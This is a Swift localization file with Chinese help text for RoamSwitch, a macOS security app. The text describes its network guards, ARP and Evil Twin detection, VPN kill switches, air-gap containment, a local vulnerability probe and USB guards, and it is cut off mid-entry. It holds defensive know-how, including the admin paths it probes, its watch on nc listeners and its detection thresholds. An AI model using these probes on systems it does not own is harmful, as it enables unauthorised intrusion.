// ─────────────────────────────────────────────────────────────────────────────
// Mirrored from the RoamSwitch app source tree — RoamSwitch 2.4.23 (build 263).
// The RoamSwitch app is the source of truth. Do NOT edit this copy: changes here
// are not compiled into the shipping app and are overwritten on the next sync.
// Regenerate with ./scripts/sync-from-roamswitch.sh — see SYNC.md.
// ─────────────────────────────────────────────────────────────────────────────
import Foundation

// Simplified Chinese (zh-Hans) content for `RoamSwitchKnowledgeBase`.
// Translated from the Japanese source (`RoamSwitchKnowledgeBaseContent_ja.swift`).
// Every entry id here must also exist in every other
// `RoamSwitchKnowledgeBaseContent_<lang>.swift` file.
extension RoamSwitchKnowledgeBase {
    static func labelsZhHans() -> MarkdownLabels {
        return MarkdownLabels(
            featuresTitle: "RoamSwitch 功能规格与内部结构指南",
            featuresIntro: "全面讲解 RoamSwitch 所有安全功能的工作原理、默认值与限制事项。",
            alertsTitle: "RoamSwitch 通知与警告消息处理指南",
            alertsIntro: "RoamSwitch 显示的通知横幅、警告和紧急弹窗一览，汇总了触发原因、自动执行的防御措施以及推荐的处理步骤。",
            settingsTitle: "RoamSwitch 设置与运维指南",
            settingsIntro: "各项设置、开关、允许列表与策略的具体配置步骤。",
            troubleshootingTitle: "RoamSwitch 故障排除与常见问题",
            troubleshootingIntro: "关于常见问题、权限与批准、Homebrew / ClamAV / blueutil 的安装、误报处理以及隐私设计的官方解答。",
            summary: "概要",
            overview: "概览",
            detailsHeading: "详细信息与触发原因",
            adviceHeading: "处理方法",
            recommendation: "推荐",
            bestPractice: "推荐设置",
            advice: "建议"
        )
    }

    static func contentZhHans() -> [LocalizedEntry] {
        var list: [LocalizedEntry] = []
        list.append(contentsOf: featuresZhHansNetwork())
        list.append(contentsOf: featuresZhHansMalware())
        list.append(contentsOf: featuresZhHansAudit())
        list.append(contentsOf: alertsZhHansNetwork())
        list.append(contentsOf: alertsZhHansMalware())
        list.append(contentsOf: settingsZhHans())
        list.append(contentsOf: troubleshootingZhHansSetup())
        list.append(contentsOf: troubleshootingZhHansOperation())
        return list
    }

    // MARK: - Features: network & devices

    private static func featuresZhHansNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_network_autoswitch",
                title: "自动切换网络安全级别 & PF 数据包过滤（三级保护）",
                summary: "将当前网络网关的 MAC 地址与已注册网络进行比对，自动应用各网络对应的保护级别。未注册的网络将应用「外出默认保护」的级别（初始值：最大锁定）。免费版即可使用。",
                details: """
                • 🟢 信任（开放 - 解除保护）：适用于家中等场所。解除防火墙，允许共享服务（SSH / SMB / 屏幕共享）和 AirDrop。
                • 🟡 标准保护（防火墙和隐身模式）：适用于公司、网络共享（热点）等场所。macOS 防火墙阻止所有传入连接，并开启隐身模式。不会响应来自外部的 ping（ICMP 回显请求），经由 Tailscale 隧道的除外。与最大锁定不同，文件共享、屏幕共享和远程登录（SSH）不会停止，但其他设备无法使用。需要接受外部连接或响应 ping 的网络，请设为 🟢 信任。
                • 🔴 最大锁定（阻断共享并停用 AirDrop）：适用于咖啡馆、公共 Wi-Fi 及未注册网络。阻止所有入站连接，拒绝来自外部的文件共享和屏幕共享连接（服务继续运行），并禁用 AirDrop。不会响应来自外部的 ping（ICMP 回显请求），经由 Tailscale 隧道的除外。远程登录（SSH）不会停止，由防火墙拒绝来自其他设备的连接。
                • 判定机制：网络变化时获取网关的 MAC 地址并与已注册网络比对。对于 DHCP 续租、Wi-Fi 漫游等网关不变的路由事件，会抑制重新判定的开销。
                • 内部结构：特权辅助程序 `RoamSwitchHelper`（通过 XPC）操作 `pfctl` 的专用锚点（anchor），在内核层面丢弃数据包。
                • 手动覆盖：可在菜单「手动覆盖」中为每个级别选择「直到网络断开 (推荐)」「仅1小时」「仅4小时」「直到手动解除」（参见 set_manual_override）。
                • 按本机状态降级（Pro，默认开启）：即使处于登记为“信任（开放）”的网络，只要本机记录有入侵迹象，就保持在标准保护。迹象是指勒索软件（诱饵文件、熵）、与 XProtect 联动的运行时威胁、凭据蜜罐令牌、浏览器凭据、反向 Shell、进程执行记录器或自动启动项（LaunchAgent/Daemon、Shell 启动文件等）中重要度为 high 以上、且发生在最近 6 小时内的记录（时间窗可用 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.DevicePosture.WindowHours -int N` 设为 1～72 小时）。由人以“解除”或“允许”关闭的记录不计入。ARP、网络设置、SSH 暴力破解、端口异常和 ClickFix 并非本机被入侵，因此不计入。只降到标准保护，不会降到最大锁定；手动覆盖期间和 Air-Gap 期间不会改变。每分钟以及记录增加时重新检查，降级和恢复时各通知一次。点击菜单中的“已确认（恢复信任）”后，此前的迹象不再计入，并立即恢复。可通过菜单中的“存在入侵迹象时，将信任网络保持在标准保护 (Pro)”关闭。
                • 切换通知：防护级别改变时（包括手动固定和最大锁定），会通知原级别、新级别和原因（手动、已登记网络、未登记网络、未连接），并保留在通知历史中。重复应用同一级别以及启动后的首次应用不会通知。按本机状态的降级与恢复使用上面的专用通知。
                """,
                recommendation: "请通过菜单「注册当前网络」注册家中或安全的办公室网络，在其他场所则保持自动应用最大锁定的状态使用。"
            ),
            LocalizedEntry(
                id: "feat_network_history_guard",
                title: "网络历史学习 & Evil Twin（仿冒 Wi-Fi）检测 (Pro)",
                summary: "在本机学习已连接 Wi-Fi 的 SSID 与网关 MAC 地址的组合。当连接到名称与以往连接过的网络极为相似的未知 SSID 时，会作为疑似「Evil Twin（伪造接入点）」发出警告。",
                details: """
                • 学习内容：按 SSID 保存观测到的网关 MAC 地址（每个 SSID 最多 8 个，支持 Mesh Wi-Fi），存储于 `~/Library/Application Support/RoamSwitch/network_history.json`。最多保存 200 个 SSID，超出时从最旧的开始删除。不会向外部发送。
                • 相似 SSID 判定：以忽略大小写的编辑距离（莱文斯坦距离）进行比较。少于 6 个字符的短名称不在判定范围内，允许的距离根据名称长度为 1～2 个字符。对于「ASUS」「TP-Link_5G」这类默认 SSID 的偶然相似不会发出警告。
                • 抑制误报：同一网关设备广播不同名称 SSID（如访客网络）的情况不在判定范围内。以新的网关 MAC 连接已知 SSID（如更换路由器）时仅记录，不发出警告。
                • 在检测到 ARP 欺骗期间会跳过记录，以免将攻击者的 MAC 学习为正规地址。
                • 由于属于实时警告，通知仅在 Pro 版中发送。已学习的历史可通过 MCP 工具 `get_network_history` 查看。
                • macOS 不会把 Wi-Fi 名称(SSID)提供给没有定位服务权限的 App。没有名称时,无法检测名称相似的伪造接入点。菜单会显示“已连接(无法获取名称)”,加密类型仍可在没有名称的情况下检查。选择该菜单项可查看原因,并可按需请求定位服务权限(RoamSwitch 不会读取 Mac 的位置)。
                """,
                recommendation: "出现警告时，请勿在该 Wi-Fi 上输入认证信息，并确认网络名称和地点是否正规。同时使用 VPN 隧道（feat_vpn_tunnel）是最可靠的对策。"
            ),
            LocalizedEntry(
                id: "feat_arp_spoof_guard",
                title: "ARP 欺骗（网络冒充）检测 & 自动阻断 (Pro)",
                summary: "检测同一网络内攻击者冒充路由器来窃听、篡改通信的 ARP 欺骗（中间人攻击）。在最大锁定状态下会立即全面断网；在其他级别下则发出通知，由用户决定是否阻断。",
                details: """
                • 检测原理：检测默认网关的 IP 地址保持不变而对应 MAC 地址突然改变的情况。除网络变化事件外，还以每 15 秒一次的独立轮询进行监视，可捕获在连接过程中才开始的攻击。
                • 检测后的行为：在最大锁定的网络上立即执行气隙隔离（feat_airgap_containment）。在信任、标准保护的网络上仅发出通知，可从菜单「端口与设备监控」中的「检测到 ARP 欺骗 — 立即全部断网」手动触发。这是为了防止路由器重启或 Mesh Wi-Fi 切换导致误触发，以及防止攻击者仅用一个伪造 ARP 就能让通信中断的滥用。
                • 默认值：菜单「检测到 ARP 欺骗（网络冒充）时自动阻止 (Pro)」。首次激活 Pro 许可证时自动开启（set_pro_default_guards）。
                • 定位：属于检测后的事后对策。事前防范由网关 ARP/NDP 固定（feat_gateway_arp_lock）和 VPN 隧道（feat_vpn_tunnel）负责。
                • 事件会以 MITRE ATT&CK T1557 记录到事件历史（feat_containment_incident_timeline）中。
                """,
                recommendation: "请保持默认启用。如需更强的中间人攻击防护，请同时使用 VPN 隧道；如需无需额外基础设施的预防措施，请同时使用网关 ARP/NDP 固定。"
            ),
            LocalizedEntry(
                id: "feat_gateway_arp_lock",
                title: "网关 ARP/NDP 固定（预防） (Pro)",
                summary: "在连接到不受信任的网络时，将网关、IPv6 路由器以及同一链路上 DNS 服务器的 MAC 地址静态固定到邻居缓存中，事先防范基于 ARP/NDP 欺骗的中间人攻击。默认关闭。",
                details: """
                • 启用方法：菜单「端口与设备监控」→「在不受信任的网络上固定网关 ARP/NDP（预防） (Pro)」。
                • 工作方式：连接时获取当前 MAC 地址，由辅助程序通过 `arp -s` / `ndp -s` 固定为 permanent 条目。固定后，内核会忽略伪造的 ARP 应答和邻居通告。
                • 范围：仅限上述 3 类条目。在信任（开放）网络上不会固定，因此重启家中路由器不会导致无法通信。每次网络变化时会先解除再重新固定。
                • 局限性（TOFU）：由于采用信任首次观测到的 MAC 的方式，如果攻击者在连接之前就已潜伏，可能会固定伪造的 MAC。若不希望依赖这一前提，请使用 VPN 隧道。
                • 会反映在 Mac 安全综合诊断的「网关 ARP 固定（预防性中间人攻击防护）」项目中。
                """,
                recommendation: "在难以准备 VPN 时，可作为轻量级的中间人攻击对策使用。也可以与 VPN 隧道同时使用（VPN 为主，此功能为辅）。"
            ),
            LocalizedEntry(
                id: "feat_vpn_tunnel",
                title: "VPN 隧道（WireGuard / Tailscale，带终止开关） (Pro)",
                summary: "在不受信任的网络上自动连接加密隧道，使中间人攻击失效。后端可在 WireGuard（配置文件）与 Tailscale（出口节点）之间选择。这是不依赖 L2（ARP/NDP）完整性的中间人攻击主力对策，无需 Network Extension 权限（entitlement）。",
                details: """
                • 选择后端：菜单「端口与设备监控」→「VPN 隧道 (不受信任网络的中间人攻击防护) (Pro)」→「后端」中选择 WireGuard 或 Tailscale。只有所选的一方会运行。
                • WireGuard：需要 Homebrew 的 `wireguard-tools`（`brew install wireguard-tools`）。通过「导入 WireGuard 配置 (.conf)…」导入配置文件。配置文件需由用户自行准备（Mullvad、IVPN、Proton VPN、自建服务器、公司提供等）。RoamSwitch 不提供 VPN 服务器。
                • WireGuard 终止开关：在 pf 的 `block drop all` 基础上仅放行「lo / 隧道接口 / 到端点的 UDP 握手 / DHCP / ICMP」。即使隧道断开期间，明文流量也不会泄露。
                • 配置文件中的 `DNS`:如果已填写,连接期间使用该 DNS,不使用 DNS 威胁防护的安全 DNS。断开后会按照 DNS 威胁防护的设置自动恢复。配置中没有 `DNS` 时,会继续使用安全 DNS。
                • Tailscale：面向已在使用 Tailscale 的用户。RoamSwitch 不负责安装和登录，只读取 `tailscale status` 并执行 `tailscale set --exit-node=<节点>`。必须选择出口节点（所有流量经由该节点）。所选节点离线时会在状态显示中提示。使用中停止时会通知一次，并且不会断开 VPN。因离线而停用的节点恢复在线后，会自动重新连接。
                • Tailscale 只能使用 Homebrew 版的 CLI：`brew install tailscale` → `sudo tailscaled install-system-daemon` → `sudo tailscale up`。应用版（App Store 版和官网下载的应用版）无法从应用外部执行 `tailscale set`，因此请在 Tailscale 应用中选择出口节点，RoamSwitch 仅负责状态显示和终止开关。
                • Tailscale 终止开关（默认关闭，需手动启用）：在 pf 中仅放行「lo / Tailscale 的 utun / CGNAT 100.64.0.0/10 / DNS / STUN 3478 / 41641 / TCP 443（不限目的地，DERP 也使用） / DHCP / ICMP」。这是比 WireGuard 宽松的「不易泄露」级别，在某些环境下可能妨碍 Tailscale 自身的连接，因此为可选项。HTTPS 和 DNS 通信不会被阻止，可能会在 VPN 之外传输。使用自建的 Headscale 时，请让它在 443 端口监听。若使用其他端口，在终止开关启用期间重新启动 Tailscale 后将无法连接。此时请先选择“断开”，再重新连接。
                • 自动应用：在不受信任的网络上连接隧道／出口节点，在受信任的网络上断开。在 WireGuard 中选择“断开”后，在切换到其他网络或选择“立即连接”之前不会连接。许可证不再有效时，切换到其他网络或选择“断开”后，会关闭隧道和终止开关并通知一次。解除许可证激活后，RoamSwitch 连接的 VPN 和终止开关会立即关闭。
                """,
                recommendation: "如果经常使用公共 Wi-Fi，这是最有效的对策。Tailscale 用户可安装 CLI 版并使用 Tailscale 后端＋出口节点；其他用户使用 `brew install wireguard-tools` 加上 VPN 服务商提供的 `.conf` 来运行 WireGuard 最为简便。"
            ),
            LocalizedEntry(
                id: "feat_airgap_containment",
                title: "紧急气隙隔离（全面断网、关闭 Wi-Fi 无线、自动恢复故障保护）",
                summary: "在检测到勒索软件、XProtect 恶意软件检测、ARP 欺骗、ClickFix 等严重威胁时，阻断所有网络收发的通用紧急隔离机制。同时会切断已经建立的连接。低置信度的触发（如 ClickFix）即使发生崩溃或重启，最多 10 分钟后通信也会自动恢复；高置信度的触发（勒索软件诱饵文件、XProtect 检测、最大防护网络中的 ARP 欺骗、从 ARP 欺骗警告中点击“立即全部断网”手动发起的 ARP 隔离）不会自动放开：完全阻断最长 1 小时后，转入继续阻止新的对外连接的降级模式。",
                details: """
                • 阻断方式：特权辅助程序向 pf 加载 `block drop all`（仅允许回环），并回读以确认已生效。不仅阻断入站，也阻断出站，可防止密钥或数据被外传至 C2 服务器。如果应用失败，最多重试 3 次（每次超时 8 秒）；仍失败时会明确提示「自动断网失败」并引导手动断网（绝不会在未隔离的情况下显示为已隔离）。
                • 同时关闭 Wi-Fi 无线：pf 阻断只是拦截数据包，无线网卡本身仍保持连接。因此在 ARP 欺骗、勒索软件、XProtect 联动的隔离中，还会通过 `networksetup` 关闭 Wi-Fi 无线本身（默认开启，内部设置 `RoamSwitch.AirGapAutoWiFiKillEnabled`）。ClickFix 防护触发的隔离不会关闭无线。
                • 解除：从紧急弹窗或通知中解除后，pf 阻断和 Wi-Fi 无线都会恢复。菜单栏中的“解除 Air-Gap 隔离”始终可用，免费版也可以，即使 Pro 许可在事件进行中过期也一样。隔离状态通知（已启动、降级、已解除、失败）同样会发送给免费用户；检测告警本身仍属于 Pro。
                • 故障保护：如果一直无人解除（包括应用崩溃或 Mac 重启之后），辅助程序端的计时器会按触发的置信度处理。低置信度（ClickFix、通用启发式检测、没有警告的普通手动气隙）：10 分钟后强制解除阻断并恢复 Wi-Fi 无线。高置信度（勒索软件诱饵文件、XProtect 检测、最大防护网络中的 ARP 欺骗、从 ARP 欺骗警告中点击“立即全部断网”手动发起的 ARP 隔离）：完全气隙最长 1 小时，之后转入降级模式。降级模式下新的对外连接（DHCP 除外）仍被阻止，但会重新打开 Wi-Fi 无线，方便您查看所连网络；它不会因时间到达而自动放开。由勒索软件诱饵文件或 XProtect 检测引起的隔离，会一直持续到您手动解除。由 ARP 欺骗引起的隔离，在您手动解除或再次检查确认原因已消除时解除。再次检查大约从完全阻断 10 分钟后开始，确认原因已消除时，无需等待 1 小时上限即可解除（与 Linux 版相同）；Wi-Fi 无线关闭期间无法读取 ARP 缓存，因此要等降级模式恢复无线后才会检查。对于 ARP 隔离，再次检查会读取 ARP 缓存（仅在网关条目缺失时，先在链路上发送 1 次 ARP 请求；它不是 IP 流量，不会被隔离拦截），只有在至少 60 秒内连续 3 次都看到网关的可信 MAC 时，才认为原因已消除（MAC 不一致、条目缺失或未完成、MAC 重复、无法读取都会重新计数）。气隙启动时以及转入降级模式时，已建立的连接都会被切断。
                • 启动闸门：Mac 刚启动、应用尚未应用策略期间，启动闸门（默认拒绝的 pf 规则）会生效，最多 90 秒后自动解除。
                """,
                recommendation: "隔离触发后，请先确认通知内容，结束可疑应用或进行扫描后再解除。若已确认是误报，可以立即解除。"
            ),
            LocalizedEntry(
                id: "feat_port_anomaly_guard",
                title: "自动阻止未知监听端口 & 开发服务器外部隔离 (Pro)",
                summary: "监视所有处于监听状态的 TCP 端口，当此前未对外公开的可执行文件突然开始在 0.0.0.0 上监听时，自动阻止外部局域网对该端口的访问。也可一键隔离开发服务器或本地 AI 服务器（仅限 127.0.0.1）。",
                details: """
                • 监视：每 2 秒扫描一次监听端口（libproc 读不到结果而改用 lsof 时，每 5 秒一次）。由于以可执行文件路径进行识别，已知应用仅更改端口号不会触发反应。启用后立即将当前状态记录为基线。
                • 自动阻止：未知可执行文件开始对外公开时，通过 pf 仅阻止来自外部的访问（Mac 本机和 localhost 仍可使用）。即使不了解恶意软件的种类，也能捕获零日攻击植入的后门。
                • 排除对象：`/System/Library` 和 `/usr/libexec` 下由 Apple 签名的系统守护进程（如 rapportd 等 Handoff、AirPlay、AirDrop 运行所需的进程）。由 `/usr/bin/python3`、`/usr/bin/nc` 等 `/usr/bin` 下通用工具发起的监听仍在监视范围内。
                • 危险服务警告：识别并警告常在无认证状态下公开的 Redis (6379)、MongoDB (27017)、Memcached (11211)、Elasticsearch (9200)、VNC (5900)，以及 Ollama (11434)、LM Studio (1234)、Gradio (7860)、vLLM (8000) 等本地 AI 服务器。
                • 开发服务器隔离：在菜单「外部公开端口」中打开目标端口，点击「🛡️ 端口安全漏洞诊断…」→「执行外部隔离」即可封锁为仅限 127.0.0.1 访问（Pro）。
                • 误报时：通过通知中的「允许」按钮或端口诊断界面永久允许。关闭此防护（或许可证失效）后，自动创建的所有阻止规则都会被解除。
                • 自动解除：连续两次确认自动阻断的端口已恢复为仅在 127.0.0.1(本机内)监听后，会自动解除该阻断并记入通知历史。若再次对网络开放，会再次阻断。手动阻断的端口不会被解除。
                • 默认值：首次激活 Pro 许可证时自动开启。检测历史可通过 MCP 的 `get_port_anomaly_incidents` 查看。
                """,
                recommendation: "请将开发服务器和本地 LLM 绑定到 `127.0.0.1` 启动（例如：`OLLAMA_HOST=127.0.0.1 ollama serve`、`npm run dev -- -H 127.0.0.1`）。"
            ),
            LocalizedEntry(
                id: "feat_active_vuln_scan",
                title: "实证型漏洞验证（主动可达性确认）— 默认关闭",
                summary: "针对在本 Mac（127.0.0.1）上检测到的服务，以最少量的只读探测确认其是否会在无认证的情况下实际响应。默认关闭，需要明确选择启用，并在每次执行时确认。",
                details: """
                • 启用方法：菜单「端口与设备监控」→「实证型漏洞验证（主动可达性确认）」。该选项只是解锁端口诊断界面中的「执行实证验证」按钮，单独开启不会发送任何内容。每次执行时也会确认「是否发送验证请求？」。
                • 仅针对 127.0.0.1：绝不会向其他主机发送任何内容。
                • 无认证确认：向 Redis（PING）、Memcached（stats）、MongoDB（listDatabases）发送单次、短超时的非破坏性探测。
                • 通用开发服务器诊断：检查 CORS 配置错误（Origin 反射＋允许凭据）、路径遍历、开放重定向、反射型 XSS（通过 GET 发送不含脚本的无害标记，确认其是否未经转义就输出到页面）和 SSRF（会请求所收到 URL 的服务器，即使该 URL 指向本机上自建的监听端口）。
                • 已知 CVE 版本比对：通过非破坏性查询获取可无认证访问的 Redis / Memcached 版本，并与已知 CVE 的受影响版本范围进行比对。不会发送攻击载荷。
                • 对开发服务器的端口（127.0.0.1），还会检查无需登录就能应答的管理页面或 API（探测 webvuln-unauth-admin）。不带 Cookie 和任何凭据，对固定的 7 个路径（/admin、/api/admin、/api/users、/api/v1/users、/api/v1/user、/actuator/env、/swagger-ui/index.html）各发送 1 次 GET，只有在应答为 200 且包含数据（非空的 JSON 数组、不是错误信息的 JSON 对象、带用户表格的 HTML、Swagger UI）时才报告。登录页面、重定向、SPA 外壳以及 {"error":"unauthorized"} 都不会报告。它不会尝试登录，不会猜测，也不会模糊测试。声明的副作用是目标日志中的痕迹和较多的请求。它用于发现只在浏览器端隐藏菜单、却没有在服务器端检查授权的应用。
                • 也可通过 MCP 工具 `run_active_vuln_scan` 执行（其探测仅发往本地主机）。
                • 在 MCP 工具的结果中，若同一检查上一次被判定为无问题，对应的发现会带有 `previouslySafeAt`（当时的时间）。这并不证明修复被撤销：同一端口上换成另一个程序时也会显示相同。
                """,
                recommendation: "仅在您想确认自己 Mac 上运行的 Redis、Docker、本地 LLM 等是否确实处于无认证即可访问的状态时启用。"
            ),
            LocalizedEntry(
                id: "feat_nmap_nse",
                title: "nmap NSE 补充扫描（实证型漏洞验证的附加层）",
                summary: "仅在「实证型漏洞验证」同时启用时，使用系统已安装的 nmap 对暴露端口额外运行「safe」类别的 NSE 脚本，以补充本产品自身探测所不具备的协议覆盖范围（SSH 主机密钥、SMTP 响应等）。结果是 nmap 自身的判定，本产品不做独立验证。",
                details: """
                • 自动执行：只要「实证型漏洞验证（主动可达性确认）」已启用即会自动执行，没有独立的开关设置。nmap 不会被自动安装——仅当系统中已安装（例如通过 Homebrew）时才会生效，否则不执行任何操作。
                • 脚本选择：`safe and not broadcast and not external`。仅靠「safe」类别本身并不足够——`broadcast` 类脚本会以多播/广播方式查询整个局域网，而不仅是目标主机；`external` 类脚本（如 `vulners.nse`）会将检测到的服务/版本实际发送给 vulners.com 等第三方。两者都违背了本产品「仅访问 127.0.0.1、绝不接触任何其他主机或外部服务器」的设计原则，因此被排除。
                • 超时：每个脚本 15 秒（`--script-timeout 15s`）。部分「safe」脚本针对非标准 HTTP API 可能无限期运行，若无此限制会导致其他端口的结果丢失。
                • 范围：与实证型漏洞验证自身相同的、已确认开放的端口。
                """,
                recommendation: "请将 nmap 的发现仅作为参考信息，核实内容后如确实相关再采取行动。"
            ),
            LocalizedEntry(
                id: "feat_usb_keyboard_guard",
                title: "非法 USB / BadUSB 物理端口防护（键盘批准 & 按键时序分析） (Pro)",
                summary: "当连接未知的 USB 键盘或改装 USB 线缆（Rubber Ducky / O.MG Cable / Flipper Zero 等）时，在批准之前拦截该设备的按键输入，防止自动命令注入。此外还会根据按键间隔分析自动脚本的迹象并发出警告。",
                details: """
                • 检测：通过 IOHIDManager 实时检测新键盘的连接。内置键盘会被自动信任。
                • 拦截：独占未批准的设备（IOHIDDevice 的 seize），使仅该设备的按键输入无法到达系统。其他键盘可正常使用。仅在无法独占时，才切换为使用辅助功能权限的 CGEventTap 进行拦截。
                • 批准：在最前端的批准窗口中选择「信任并允许」或「拒绝并保持拦截」。允许的键盘会被加入允许列表。
                • 按键时序分析：即使在拦截期间也会测量该设备的按键间隔。在 5 次以上的输入中，若平均间隔不超过 12ms，或平均不超过 45ms 且极为均匀（变异系数不超过 0.35），则作为「自动化(脚本)输入的迹象」发出警告。这是捕捉人类打字所没有的机械速度与均匀性的辅助信号，不影响拦截判断本身。
                • 默认关闭。通过菜单「端口与设备监控」→「非法 USB / BadUSB 物理端口防护 (Pro)」启用，并在「USB / BadUSB 防护设置…」中管理允许列表。启用时，macOS 会请求“输入监控”权限。未允许则无法发现新连接的键盘。
                """,
                recommendation: "使用外接键盘时，请只将自己连接的键盘通过「信任并允许」注册。出现脚本迹象警告的设备，请务必拒绝并拔下。"
            ),
            LocalizedEntry(
                id: "feat_usb_storage_guard",
                title: "自动阻止非法 USB 存储设备 & ClamAV 自动扫描 (Pro)",
                summary: "当连接不在允许列表中的 U 盘或外部存储设备时，会询问您是允许还是弹出，在您回答之前不会挂载（系统扩展未运行时，以只读方式挂载）。已允许的设备连接后即可按设定的权限使用，ClamAV 扫描在后台进行。",
                details: """
                • 监视：通过 DiskArbitration 即时捕获外部、可移动卷的挂载。
                • 未注册设备：显示可选择「允许读写」「以只读方式允许」「退出」的对话框。在您回答之前不会挂载（系统扩展未运行时，以只读方式重新挂载）。选择退出后会立即卸载并弹出。
                • 已允许设备：连接时立即应用允许列表中的权限（只读 / 读写均可），并在设备可用的状态下于后台进行 ClamAV 扫描。只有硬件标识与允许时不同的设备，才会在扫描结束前保持只读。
                • 感染时：检测到恶意软件后会自动弹出并发送紧急通知。
                • 支持重新格式化：即使卷 UUID 发生变化，只要包含序列号在内的硬件标识符一致，就会视为同一驱动器并沿用允许设置（仅厂商 ID/产品 ID 一致不视为匹配）。
                • 范围：用于防止通过存储设备外传数据或带入恶意载荷。伪装成键盘的 HID 型 BadUSB 由 feat_usb_keyboard_guard 负责。
                """,
                recommendation: "请只将工作中使用的安全 U 盘加入允许列表；在处理机密数据的 Mac 上，建议以「只读」方式允许。"
            ),
            LocalizedEntry(
                id: "feat_bluetooth_guard",
                title: "在不受信任的网络自动关闭 Bluetooth (Pro)",
                summary: "连接到应用最大锁定的外出网络时，自动关闭 Bluetooth，减少遭受非法配对和 BLE 攻击的风险。回到受信任的网络后会自动恢复。",
                details: """
                • 工具协作：macOS 没有供应用切换 Bluetooth 电源的公开 API，因此使用 Homebrew 的开源工具 `blueutil`（`brew install blueutil`）。未安装时，菜单中会显示安装引导。
                • 恢复：仅当关闭前 Bluetooth 处于开启状态时，才会在受信任的网络上重新开启。不会覆盖用户在外出期间自行切换的状态。
                • 默认关闭：许多人在咖啡馆使用 AirPods 等设备，擅自切断音频会造成不便，因此需手动启用。
                • 如果之后找不到 blueutil,该防护什么也不会做。菜单会显示“找不到 blueutil,已停止”,并发送一条通知。
                """,
                recommendation: "如果在外出时不使用 Bluetooth 设备，请启用此功能，防止周围的无线探测和非法配对。"
            ),
            LocalizedEntry(
                id: "feat_beacon_periodicity_watch",
                title: "周期性通信检测 (Pro,默认关闭)",
                summary: "当这台 Mac 上的某个程序以几乎固定的间隔,反复向同一个目标建立新连接时通知您。更新检查和同步程序会这样做,按固定周期联系自己服务器的恶意软件也会这样做,所以通知只说明这些连接是周期性的,不会阻止任何东西。仅限 Pro,默认关闭。",
                details: """
                • 打开方式:菜单项「周期性通信检测 (Pro)」。即使有 Pro,默认也是关闭的。它运行在 RoamSwitch 的网络扩展(与链接保护相同的那个)之上,所以扩展未获批准时什么都不做(`get_guard_status` 中显示为关闭,并带有 `system_extension_not_approved` 或 `system_extension_not_active`)。
                • 什么算周期性:一个程序向一个目标发起的新的出站 TCP 连接,间隔至少 12 次,平均间隔在 20 秒到 15 分钟之间,离散程度(变异系数)不超过 0.2。它只说明连接是周期性的,不判断原因,因为更新检查、同步程序和健康检查也是周期性的。它不统计 UDP(QUIC);只保持一条连接不断开的程序不会建立新连接,所以看不到;间隔不规则的也不在范围内。
                • 通知内容:写明程序和目标、平均间隔(秒)和连续连接的次数,并给出程序的路径、签名(团队 ID 或未签名)、离散程度、时间跨度(分钟)以及启动它的程序。同一个序列每天最多通知一次。一次发现很多个时,先逐条通知 5 个,其余合并成一条通知。只通知,不阻止任何东西。
                • 一开始就不通知的:带有 30 家知名开发者(浏览器、同步、邮件和即时通讯、更新程序、开发工具,例如 Google、Microsoft、Mozilla、Dropbox、Slack、Zoom、Tailscale、Docker、GitHub、Anthropic)有效签名的程序,系统文件夹中 macOS 自带的程序,以及 RoamSwitch 自己的程序。Apple 的 ssh、scp、sftp 按固定间隔连接私有地址 22 端口的情况,不通知,只记在通知历史里。连接到 RoamSwitch 事件转发目标的通信始终会通知,也无法停止,因为不起作用的目标必须被看到。
                • 停止通知:使用通知上的按钮,或在菜单项「已停止的周期性通信通知…」中输入。可以停止的有三种:签名的团队 ID(该开发者的所有程序,签名必须有效)、程序路径(仅该路径)、通信目标(主机名或 IP 地址,端口可省略,必须完全一致)。通知上有停止这家公司通知的按钮、停止这个程序通知的按钮和「仅停止此通信目标」。
                • 按通信目标停止:「仅停止此通信目标」停止的是通知中的程序与该通信目标的组合,只针对这个程序连接该目标的情况。当一个程序连接很多目标时(例如运行虚拟机的应用),不必再停止整个程序。对于通知无法用团队 ID 或路径指明的程序(shell、解释器、python 或 curl 这类网络工具,或身份不明的程序),这个按钮会针对所有程序停止该目标。
                • 已停止通知的列表把开发者名称显示为「开发者名称(团队 ID …)」,找不到名称时显示「开发者名称未知(团队 ID …)」。名称是添加条目时从签名中读取的,只用于显示,从不用于匹配。条目没有期限,在您恢复之前一直保持停止。列表最多 64 条,通知上的按钮每天最多能停止 20 条。窗口里的「恢复所有已停止的通知」可以清空列表。已停止的通知不会发送,也不会记入通知历史。
                • MCP:`get_guard_status` 的 `beaconPeriodicityWatch` 项带有 `userExclusionCount` 和 `userExclusions`(kind、value、配对的程序、developerName、addedAt、source),只读。无法通过 MCP 停止或恢复任何通知。`source` 表示该条目的添加方式(通知上的按钮或手动输入)。旧版本保存的条目没有此字段。
                """,
                recommendation: "出现通知时,请确认程序的来源和通信目标。认识的话,用通知上的按钮停止它的通知。不认识的话,查看程序的路径、签名和启动它的程序。"
            ),
        ]
    }

    // MARK: - Features: malware & web protection

    private static func featuresZhHansMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_webmail_download_guard",
                title: "网页与邮件保护（下载文件自动扫描 & 自动隔离） (Pro)",
                summary: "通过 FSEvents 监视从浏览器、邮件、Slack、Discord 等保存的文件，使用静态特征检测和 ClamAV 自动扫描，并将威胁隔离到隔离文件夹。",
                details: """
                • 监视对象：默认为 `~/Downloads`、`~/Desktop`、`~/Documents` 以及邮件的下载文件夹。可通过「⚙️ 管理监控文件夹…」添加或删除。
                • 识别下载来源：根据 macOS 附加的 `com.apple.quarantine` 扩展属性判断下载来源应用。
                • 双重检测：执行本机静态特征检测（如反向 Shell 的典型命令等，未安装 ClamAV 也可运行）和 ClamAV 检测。由静态特征检测到的文件无论 ClamAV 结果如何都会被隔离；若 ClamAV 未匹配，通知中会注明「可能是误报」。
                • 隔离：威胁会被移动到 `~/Library/Application Support/RoamSwitch/Quarantine/`（不会删除）。移动失败时会明确提示「隔离失败」，并引导手动删除。
                • EICAR 测试文件：对于业界标准的无害测试签名，既不隔离也不阻止，也不发出通知，仅记录到通知历史中（feat_notification_history）。
                • 首次访问文件夹：在 macOS 的访问权限对话框出现之前，会显示一次说明，解释这是扫描功能所需的正规权限。
                • 关于 Pickle 格式 AI 模型的警告，请参见 feat_ai_model_guard。
                """,
                recommendation: "请在安装 ClamAV 后启用此功能；如果浏览器的保存位置设置为自定义文件夹，请将其添加到监控文件夹中。"
            ),
            LocalizedEntry(
                id: "feat_web_rules",
                title: "Web Shell 与恶意 Web 代码检测（PHP / JS / JSP / ASP / .htaccess）(Pro)",
